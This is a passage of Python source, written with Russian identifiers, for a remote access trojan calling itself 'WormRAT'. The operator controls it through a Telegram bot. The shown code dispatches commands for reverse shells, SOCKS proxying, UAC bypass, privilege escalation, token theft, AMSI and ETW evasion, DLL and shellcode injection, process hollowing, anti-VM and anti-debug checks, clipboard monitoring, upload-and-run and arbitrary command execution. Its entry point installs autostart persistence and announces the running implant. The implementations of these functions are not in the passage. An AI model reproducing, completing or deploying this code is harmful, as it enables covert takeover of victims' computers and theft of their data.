        tg_отправить(f"<pre>{html.escape(драйверы())}</pre>", rkb_система())
        return
    if т == "⏱ Аптайм":
        tg_отправить(аптайм(), rkb_система())
        return
    if т == "🖥 RDP вкл":
        tg_отправить(rdp_вкл(), rkb_система())
        return
    if т == "🖥 RDP выкл":
        tg_отправить(rdp_выкл(), rkb_система())
        return
    if т == "❌ Убить процесс":
        СОСТОЯНИЕ["ожидание"] = "process_kill"
        tg_отправить("❌ Введи имя процесса (например notepad.exe):", rkb_система())
        return
    if т == "▶️ Запустить процесс":
        СОСТОЯНИЕ["ожидание"] = "process_start"
        tg_отправить("▶️ Введи путь к exe:", rkb_система())
        return
    if т == "▶️ Старт службы":
        СОСТОЯНИЕ["ожидание"] = "service_start"
        tg_отправить("▶️ Введи имя службы:", rkb_система())
        return
    if т == "⏹ Стоп службы":
        СОСТОЯНИЕ["ожидание"] = "service_stop"
        tg_отправить("⏹ Введи имя службы:", rkb_система())
        return

    # --- сеть ---
    if т == "Соединения":
        tg_отправить(f"<pre>{html.escape(netstat())}</pre>", rkb_сеть())
        return
    if т == "Wi-Fi все":
        tg_отправить(f"<pre>{html.escape(wifi_профили())}</pre>", rkb_сеть())
        return
    if т == "Wi-Fi текущий":
        tg_отправить(f"<pre>{html.escape(wifi_текущий())}</pre>", rkb_сеть())
        return
    if т == "IP-конфиг":
        tg_отправить(f"<pre>{html.escape(ipconfig())}</pre>", rkb_сеть())
        return
    if т == "Браузеры":
        tg_отправить(f"<pre>{html.escape(браузеры())}</pre>", rkb_сеть())
        return
    if т == "Программы":
        tg_отправить(f"<pre>{html.escape(установленные_программы())}</pre>", rkb_сеть())
        return
    if т == "👥 Пользователи":
        tg_отправить(f"<pre>{html.escape(пользователи())}</pre>", rkb_сеть())
        return
    if т == "🔌 Порты":
        tg_отправить(f"<pre>{html.escape(порты())}</pre>", rkb_сеть())
        return
    if т == "📡 Ping":
        СОСТОЯНИЕ["ожидание"] = "ping"
        tg_отправить("📡 Введи хост:", rkb_сеть())
        return
    if т == "🔍 DNS":
        СОСТОЯНИЕ["ожидание"] = "dns"
        tg_отправить("🔍 Введи хост:", rkb_сеть())
        return
    if т == "🧭 Traceroute":
        СОСТОЯНИЕ["ожидание"] = "traceroute"
        tg_отправить("🧭 Введи хост:", rkb_сеть())
        return
    if т == "🔗 Reverse shell":
        СОСТОЯНИЕ["ожидание"] = "reverse_shell"
        tg_отправить("🔗 Введи хост:порт (например 1.2.3.4:4444):", rkb_сеть())
        return
    if т == "🧦 SOCKS":
        СОСТОЯНИЕ["ожидание"] = "socks"
        tg_отправить("🧦 Введи порт (например 1080):", rkb_сеть())
        return
    if т == "🔀 Port forward":
        СОСТОЯНИЕ["ожидание"] = "port_forward"
        tg_отправить("🔀 Введи локальный_порт|хост:порт (например 8080|127.0.0.1:80):", rkb_сеть())
        return
    if т == "🧅 Tor":
        tg_отправить(tor_start(), rkb_сеть())
        return
    if т == "🧦 Стоп SOCKS":
        tg_отправить(socks_stop(), rkb_сеть())
        return
    if т == "🔀 Стоп forward":
        tg_отправить(port_forward_stop(), rkb_сеть())
        return

    # --- эффекты ---
    if т == "💬 Окно-сообщение":
        СОСТОЯНИЕ["ожидание"] = "msg"
        tg_отправить("💬 Введи текст сообщения:", rkb_эффекты())
        return
    if т == "🔊 Писк":
        tg_отправить(писк(), rkb_эффекты())
        return
    if т == "🖼 Обои":
        СОСТОЯНИЕ["ожидание"] = "wallpaper"
        tg_отправить("🖼 Введи путь к картинке:", rkb_эффекты())
        return
    if т == "🌐 Открыть URL":
        СОСТОЯНИЕ["ожидание"] = "open_url"
        tg_отправить("🌐 Введи URL:", rkb_эффекты())
        return
    if т == "🔊 Громкость":
        СОСТОЯНИЕ["ожидание"] = "volume"
        tg_отправить("🔊 Введи уровень 0-100 (или пусто — показать):", rkb_эффекты())
        return
    if т == "🔆 Яркость":
        СОСТОЯНИЕ["ожидание"] = "brightness"
        tg_отправить("🔆 Введи уровень 0-100 (или пусто — показать):", rkb_эффекты())
        return
    if т == "🗣 Голос":
        СОСТОЯНИЕ["ожидание"] = "speak"
        tg_отправить("🗣 Введи текст для озвучки:", rkb_эффекты())
        return
    if т == "🎵 Музыка":
        СОСТОЯНИЕ["ожидание"] = "play_audio"
        tg_отправить("🎵 Отправь аудиофайл (документом) — wav/mp3/ogg.", rkb_эффекты())
        return
    if т == "⏹ Стоп аудио":
        tg_отправить(остановить_аудио(), rkb_эффекты())
        return

    # --- буфер ---
    if т == "📥 Буфер получить":
        tg_отправить(f"📋 Буфер:\n<pre>{html.escape(получить_буфер())}</pre>", rkb_буфер())
        return
    if т == "📤 Буфер установить":
        СОСТОЯНИЕ["ожидание"] = "clipboard_set"
        tg_отправить("📤 Введи текст для буфера:", rkb_буфер())
        return
    if т == "🧹 Буфер очистить":
        tg_отправить(очистить_буфер(), rkb_буфер())
        return
    if т == "👁 Буфер монитор":
        tg_отправить(clipboard_monitor_start(), rkb_буфер())
        return

    # --- стелс ---
    if т == "🔍 Anti-VM":
        tg_отправить(anti_vm(), rkb_стелс())
        return
    if т == "🔍 Anti-Debug":
        tg_отправить(anti_debug(), rkb_стелс())
        return
    if т == "🔍 Anti-Sandbox":
        tg_отправить(anti_sandbox(), rkb_стелс())
        return
    if т == "🎭 Маскировка":
        tg_отправить(masquerade(), rkb_стелс())
        return
    if т == "⬆️ UAC bypass":
        tg_отправить(uac_bypass(), rkb_стелс())
        return
    if т == "👑 Privilege escalation":
        tg_отправить(priv_esc(), rkb_стелс())
        return
    if т == "🔑 Token steal":
        СОСТОЯНИЕ["ожидание"] = "steal_token"
        tg_отправить("🔑 Введи pid:", rkb_стелс())
        return
    if т == "🛡 AMSI bypass":
        tg_отправить(amsi_bypass(), rkb_стелс())
        return
    if т == "🛡 ETW patch":
        tg_отправить(etw_patch(), rkb_стелс())
        return
    if т == "🧬 Unhook ntdll":
        tg_отправить(unhook_ntdll(), rkb_стелс())
        return
    if т == "💉 Inject DLL":
        СОСТОЯНИЕ["ожидание"] = "inject_dll"
        tg_отправить("💉 Введи pid|путь_к_dll:", rkb_стелс())
        return
    if т == "💉 Inject shellcode":
        СОСТОЯНИЕ["ожидание"] = "inject_shellcode"
        tg_отправить("💉 Введи pid|shellcode_hex:", rkb_стелс())
        return
    if т == "🕳 Hollow process":
        СОСТОЯНИЕ["ожидание"] = "hollow_process"
        tg_отправить("🕳 Введи target_exe|payload_exe:", rkb_стелс())
        return
    if т == "🔑 Steal token":
        СОСТОЯНИЕ["ожидание"] = "steal_token"
        tg_отправить("🔑 Введи pid:", rkb_стелс())
        return
    if т == "🙈 Hide thread":
        tg_отправить(hide_thread(), rkb_стелс())
        return
    if т == "🐕 Watchdog":
        tg_отправить(watchdog_start(), rkb_стелс())
        return
    if т == "⏹ Стоп watchdog":
        tg_отправить(watchdog_stop(), rkb_стелс())
        return

    # --- ожидание ввода ---
    ожидание = СОСТОЯНИЕ.get("ожидание")
    СОСТОЯНИЕ["ожидание"] = None

    if ожидание == "cmd":
        tg_отправить(f"<pre>{html.escape(выполнить_cmd(текст))}</pre>", rkb_главная())
        return
    if ожидание == "ls":
        tg_отправить(f"<pre>{html.escape(список_файлов(текст))}</pre>", rkb_файлы())
        return
    if ожидание == "cd":
        tg_отправить(f"<pre>{html.escape(перейти_в_папку(текст))}</pre>", rkb_файлы())
        return
    if ожидание == "rm":
        tg_отправить(удалить_файл(текст), rkb_файлы())
        return
    if ожидание == "mkdir":
        tg_отправить(создать_папку(текст), rkb_файлы())
        return
    if ожидание == "search":
        tg_отправить(f"<pre>{html.escape(поиск_файлов(текст))}</pre>", rkb_файлы())
        return
    if ожидание == "download":
        данные = скачать_файл(текст)
        if данные:
            tg_отправить_документ(данные, os.path.basename(текст), f"⬇️ {html.escape(текст)}", rkb_файлы())
        else:
            tg_отправить(f"❌ Не смог скачать {html.escape(текст)}", rkb_файлы())
        return
    if ожидание == "upload_path":
        СОСТОЯНИЕ["путь_загрузки"] = текст
        СОСТОЯНИЕ["ожидание"] = "upload_file"
        tg_отправить("⬆️ Теперь отправь файл (документ):", rkb_файлы())
        return
    if ожидание == "upload_file":
        СОСТОЯНИЕ["ожидание"] = "upload_file"
        tg_отправить("⬆️ Жду файл (документ), не текст.", rkb_файлы())
        return
    if ожидание == "upload_run":
        СОСТОЯНИЕ["ожидание"] = "upload_run"
        tg_отправить("📥 Жду файл (документ), не текст.", rkb_файлы())
        return
    if ожидание == "play_audio":
        СОСТОЯНИЕ["ожидание"] = "play_audio"
        tg_отправить("🎵 Жду аудиофайл (документ), не текст.", rkb_эффекты())
        return
    if ожидание == "kb_type":
        tg_отправить(ввести_текст(текст), rkb_управление())
        return
    if ожидание == "mouse_move":
        try:
            x, y = текст.split(",")
            tg_отправить(двигать_мышь(x.strip(), y.strip()), rkb_управление())
        except Exception:
            tg_отправить("❌ Формат: x,y", rkb_управление())
        return
    if ожидание == "msg":
        tg_отправить(показать_окно(текст), rkb_эффекты())
        return
    if ожидание == "wallpaper":
        tg_отправить(сменить_обои(текст), rkb_эффекты())
        return
    if ожидание == "open_url":
        tg_отправить(открыть_url(текст), rkb_эффекты())
        return
    if ожидание == "volume":
        tg_отправить(громкость(текст if текст.strip() else None), rkb_эффекты())
        return
    if ожидание == "brightness":
        tg_отправить(яркость(текст if текст.strip() else None), rkb_эффекты())
        return
    if ожидание == "speak":
        tg_отправить(сказать(текст), rkb_эффекты())
        return
    if ожидание == "audio_custom":
        try:
            сек = int(текст.strip())
            if 1 <= сек <= 120:
                _записать_и_отправить(сек)
            else:
                tg_отправить("❌ 1-120", rkb_звук())
        except Exception:
            tg_отправить("❌ Число", rkb_звук())
        return
    if ожидание == "clipboard_set":
        tg_отправить(установить_буфер(текст), rkb_буфер())
        return
    if ожидание == "registry_read":
        tg_отправить(f"<pre>{html.escape(реестр_чтение(текст))}</pre>", rkb_система())
        return
    if ожидание == "registry_write":
        части = текст.split("|")
        if len(части) < 3:
            tg_отправить("❌ Формат: путь|имя|значение", rkb_система())
            return
        tg_отправить(реестр_запись(части[0].strip(), части[1].strip(), части[2].strip()), rkb_система())
        return
    if ожидание == "registry_delete":
        части = текст.split("|")
        if len(части) < 2:
            tg_отправить("❌ Формат: путь|имя", rkb_система())
            return
        tg_отправить(реестр_удаление(части[0].strip(), части[1].strip()), rkb_система())
        return
    if ожидание == "process_kill":
        tg_отправить(убить_процесс(текст), rkb_система())
        return
    if ожидание == "process_start":
        tg_отправить(запустить_процесс(текст), rkb_система())
        return
    if ожидание == "service_start":
        tg_отправить(служба_старт(текст), rkb_система())
        return
    if ожидание == "service_stop":
        tg_отправить(служба_стоп(текст), rkb_система())
        return
    if ожидание == "ping":
        tg_отправить(f"<pre>{html.escape(пинг(текст))}</pre>", rkb_сеть())
        return
    if ожидание == "dns":
        tg_отправить(f"<pre>{html.escape(dns_lookup(текст))}</pre>", rkb_сеть())
        return
    if ожидание == "traceroute":
        tg_отправить(f"<pre>{html.escape(traceroute(текст))}</pre>", rkb_сеть())
        return
    if ожидание == "reverse_shell":
        try:
            хост, порт = текст.rsplit(":", 1)
            tg_отправить(reverse_shell(хост.strip(), int(порт.strip())), rkb_сеть())
        except Exception:
            tg_отправить("❌ Формат: хост:порт", rkb_сеть())
        return
    if ожидание == "socks":
        try:
            tg_отправить(socks_start(int(текст.strip())), rkb_сеть())
        except Exception:
            tg_отправить("❌ Введи порт числом", rkb_сеть())
        return
    if ожидание == "port_forward":
        части = текст.split("|")
        if len(части) < 2:
            tg_отправить("❌ Формат: локальный_порт|хост:порт", rkb_сеть())
            return
        tg_отправить(port_forward_start(части[0].strip(), части[1].strip()), rkb_сеть())
        return
    if ожидание == "inject_dll":
        части = текст.split("|")
        if len(части) < 2:
            tg_отправить("❌ Формат: pid|путь_к_dll", rkb_стелс())
            return
        tg_отправить(inject_dll(части[0].strip(), части[1].strip()), rkb_стелс())
        return
    if ожидание == "inject_shellcode":
        части = текст.split("|")
        if len(части) < 2:
            tg_отправить("❌ Формат: pid|shellcode_hex", rkb_стелс())
            return
        tg_отправить(inject_shellcode(части[0].strip(), части[1].strip()), rkb_стелс())
        return
    if ожидание == "hollow_process":
        части = текст.split("|")
        if len(части) < 2:
            tg_отправить("❌ Формат: target_exe|payload_exe", rkb_стелс())
            return
        tg_отправить(hollow_process(части[0].strip(), части[1].strip()), rkb_стелс())
        return
    if ожидание == "steal_token":
        tg_отправить(steal_token(текст.strip()), rkb_стелс())
        return

    tg_отправить("❔ Не понял. /start — меню", rkb_главная())

# ============================================================
# ЗАГРУЗКА ФАЙЛА
# ============================================================
def обработать_документ(doc):
    ожидание = СОСТОЯНИЕ.get("ожидание")
    if ожидание not in ("upload_file", "upload_run", "play_audio"):
        tg_отправить("❔ Сейчас не жду файл. Нажми «Загрузить» и укажи путь.", rkb_главная())
        return
    file_id = doc.get("file_id")
    r = _tg_вызов("getFile", {"file_id": file_id})
    if not r.get("ok"):
        tg_отправить("❌ Не удалось получить файл", rkb_главная())
        return
    file_path = r["result"]["file_path"]
    url = f"https://api.telegram.org/file/bot{ТОКЕН}/{file_path}"
    try:
        данные = urllib.request.urlopen(url, timeout=60, context=_SSL_CTX).read()
    except Exception as e:
        tg_отправить(f"❌ Ошибка скачивания: {html.escape(str(e))}", rkb_главная())
        return

    имя = doc.get("file_name") or f"file_{int(time.time())}.bin"

    if ожидание == "play_audio":
        res = проиграть_аудио(данные, имя)
        СОСТОЯНИЕ["ожидание"] = None
        tg_отправить(f"<pre>{html.escape(res)}</pre>", rkb_эффекты())
        return

    if ожидание == "upload_run":
        res = загрузить_и_запустить(данные, имя)
        СОСТОЯНИЕ["ожидание"] = None
        tg_отправить(f"<pre>{html.escape(res)}</pre>", rkb_файлы())
        return

    цель = СОСТОЯНИЕ.get("путь_загрузки") or "C:\\Users\\Public\\uploaded.bin"
    res = загрузить_файл(цель, данные)
    СОСТОЯНИЕ["путь_загрузки"] = None
    СОСТОЯНИЕ["ожидание"] = None
    tg_отправить(f"⬆️ {html.escape(res)} → {html.escape(цель)}", rkb_файлы())

# ============================================================
# ОПРОС TELEGRAM
# ============================================================
_ПАПКА_ДАННЫХ = _папка_данных()
_ФАЙЛ_OFFSET = os.path.join(_ПАПКА_ДАННЫХ, "worm_offset.txt")

def _загрузить_offset():
    try:
        with open(_ФАЙЛ_OFFSET, "r", encoding="utf-8") as f:
            return int(f.read().strip())
    except Exception:
        return 0

def _сохранить_offset(offset):
    try:
        with open(_ФАЙЛ_OFFSET, "w", encoding="utf-8") as f:
            f.write(str(offset))
    except Exception:
        pass

def цикл_опроса():
    offset = _загрузить_offset()
    while True:
        try:
            r = _tg_вызов("getUpdates", {
                "offset": offset + 1,
                "timeout": ТАЙМАУТ_ОПРОСА,
                "allowed_updates": json.dumps(["message", "callback_query"]),
            })
            if not r.get("ok"):
                time.sleep(2)
                continue
            for upd in r.get("result", []):
                offset = max(offset, upd.get("update_id", 0))
                _сохранить_offset(offset)
                if "callback_query" in upd:
                    try:
                        tg_ответ_на_кнопку(upd["callback_query"].get("id"))
                    except Exception:
                        pass
                elif "message" in upd:
                    msg = upd["message"]
                    if "document" in msg:
                        try:
                            обработать_документ(msg["document"])
                        except Exception as e:
                            print("[!] документ:", e)
                        continue
                    if "audio" in msg:
                        a = msg["audio"]
                        mime = a.get("mime_type", "")
                        if "mpeg" in mime or "mp3" in mime:
                            расширение = ".mp3"
                        elif "ogg" in mime or "opus" in mime:
                            расширение = ".ogg"
                        elif "wav" in mime:
                            расширение = ".wav"
                        elif "flac" in mime:
                            расширение = ".flac"
                        elif "mp4" in mime or "m4a" in mime:
                            расширение = ".m4a"
                        else:
                            расширение = ".bin"
                        a["file_name"] = a.get("file_name") or f"audio_{int(time.time())}{расширение}"
                        try:
                            обработать_документ(a)
                        except Exception as e:
                            print("[!] аудио:", e)
                        continue
                    if "voice" in msg:
                        v = msg["voice"]
                        v["file_name"] = v.get("file_name") or f"voice_{int(time.time())}.ogg"
                        try:
                            обработать_документ(v)
                        except Exception as e:
                            print("[!] голосовое:", e)
                        continue
                    текст = msg.get("text", "")
                    if текст == "/start":
                        tg_отправить("🐛 <b>WormRAT</b>\nВыбери раздел:", rkb_главная())
                    elif текст:
                        try:
                            обработать_текст(текст)
                        except Exception as e:
                            print("[!] текст:", e)
        except Exception as e:
            print("[!] опрос:", e)
            time.sleep(3)

# ============================================================
# ЗАПУСК
# ============================================================
def main():
    _анти_отладка()
    _уведомить_старт()
    tg_отправить("🟢 <b>Имплант запущен</b>\n/start — меню", rkb_главная())
    try:
        автозапуск()
    except Exception:
        pass
    цикл_опроса()

if __name__ == "__main__":
    main()
